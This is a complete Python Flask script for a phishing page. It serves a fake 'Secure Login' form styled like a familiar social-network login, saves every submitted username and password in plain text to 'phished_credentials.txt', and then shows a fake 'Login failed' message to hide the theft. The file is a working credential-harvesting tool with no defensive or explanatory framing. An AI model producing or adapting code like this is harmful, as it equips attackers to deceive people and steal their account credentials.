from flask import Flask, request, render_template_string

app = Flask(__name__)

@app.route("/", methods=["GET", "POST"])
def login():
    if request.method == "POST":
        user = request.form.get("username")
        pwd = request.form.get("password")
        with open("phished_credentials.txt", "a") as f:
            f.write(f"Username: {user}, Password: {pwd}\n")
        return "<h3 style='color:red;'>Login failed. Please try again later.</h3>"

    return render_template_string("""
    <!DOCTYPE html>
    <html lang="en">
    <head>
        <meta charset="UTF-8">
        <title>Secure Login</title>
        <style>
            body {
                background-color: #f0f2f5;
                font-family: Arial, sans-serif;
                display: flex;
                height: 100vh;
                align-items: center;
                justify-content: center;
            }
            .login-container {
                background-color: white;
                padding: 40px;
                border-radius: 10px;
                box-shadow: 0 0 10px rgba(0,0,0,0.1);
                width: 300px;
                text-align: center;
            }
            input[type="text"], input[type="password"] {
                width: 90%;
                padding: 10px;
                margin: 10px 0;
                border: 1px solid #ccc;
                border-radius: 5px;
            }
            input[type="submit"] {
                width: 95%;
                padding: 10px;
                background-color: #1877f2;
                border: none;
                color: white;
                font-weight: bold;
                border-radius: 5px;
                cursor: pointer;
            }
            input[type="submit"]:hover {
                background-color: #155dc1;
            }
            h2 {
                margin-bottom: 20px;
                color: #333;
            }
        </style>
    </head>
    <body>
        <div class="login-container">
            <h2>Login</h2>
            <form method="post">
                <input name="username" type="text" placeholder="Email or Username" required><br>
                <input name="password" type="password" placeholder="Password" required><br>
                <input type="submit" value="Login">
            </form>
        </div>
    </body>
    </html>
    """)

if __name__ == "__main__":
    app.run(debug=True)
